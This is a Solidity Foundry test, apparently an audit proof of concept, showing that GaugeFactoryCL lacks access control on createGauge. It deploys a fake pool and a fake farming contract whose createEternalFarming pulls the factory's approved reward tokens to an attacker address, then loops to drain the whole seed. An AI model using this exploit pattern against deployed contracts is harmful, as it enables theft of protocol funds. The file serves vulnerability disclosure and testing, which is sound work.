// SPDX-License-Identifier: MIT
pragma solidity 0.8.13;

import "forge-std/Test.sol";
import "./MocksA.sol";
import {GaugeFactoryCL} from "../../contracts/AlgebraCLVe33/GaugeFactoryCL.sol";
import {IGaugeManager} from "../../contracts/interfaces/IGaugeManager.sol";
import {IAlgebraEternalFarming} from "@cryptoalgebra/integral-farming/contracts/interfaces/IAlgebraEternalFarming.sol";
import {IncentiveKey} from "@cryptoalgebra/integral-farming/contracts/base/IncentiveKey.sol";

contract RegistryA01 {
    function hasRole(bytes memory, address) external pure returns (bool) { return false; }
    function emergencyCouncil() external pure returns (address) { return address(0); }
}

contract PoolApiStorageA01 {
    function pairToDeployer(address) external pure returns (address) { return address(0); }
}

/// attacker-made "pool": only the views GaugeFactoryCL / GaugeCL constructor read
contract FakePoolA01 {
    function tickSpacing() external pure returns (int24) { return 60; }
    function plugin() external pure returns (address) { return address(0xBEEF); }
    function communityVault() external pure returns (address) { return address(0xCAFE); }
}

/// attacker-made "eternal farming": pulls whatever the factory approved to it
contract FakeFarmingA01 {
    address public immutable thief;
    uint256 public n;
    constructor(address _thief) { thief = _thief; }
    function numOfIncentives() external view returns (uint256) { return n; }
    function createEternalFarming(
        IncentiveKey memory key,
        IAlgebraEternalFarming.IncentiveParams memory params,
        address,
        address
    ) external returns (address) {
        n++;
        MockERC20A(address(key.rewardToken)).transferFrom(msg.sender, thief, params.reward);
        return address(0);
    }
}

contract A01_GaugeFactoryCLDrain is Test {
    GaugeFactoryCL factory;
    MockERC20A black;

    function setUp() public {
        black = new MockERC20A("BLACK", "BLACK", 18);
        factory = new GaugeFactoryCL();
        factory.initialize(address(new RegistryA01()));
        factory.setAlgebraPoolApi(address(new PoolApiStorageA01()));
        // the factory is pre-funded with BLACK so that each new CL gauge can seed its eternal farming (1e10 each)
        black.mint(address(factory), 100 * 1e10);
    }

    function test_A01_anyoneDrainsFactoryRewardSeed() public {
        address attacker = address(0xA77AC);
        vm.startPrank(attacker);
        FakePoolA01 pool = new FakePoolA01();
        FakeFarmingA01 farm = new FakeFarmingA01(attacker);
        IGaugeManager.FarmingParam memory fp = IGaugeManager.FarmingParam(address(0), address(farm), address(0));
        for (uint256 i = 0; i < 100; i++) {
            // no access control: attacker is neither owner, GAUGE_ADMIN nor GaugeManager
            factory.createGauge(address(black), address(1), address(pool), attacker, address(0), address(0), true, fp, address(black));
        }
        vm.stopPrank();

        assertEq(black.balanceOf(address(factory)), 0, "factory seed drained");
        assertEq(black.balanceOf(attacker), 100 * 1e10, "attacker holds the seed");
        assertEq(factory.length(), 100, "100 junk gauges registered in factory");
    }
}
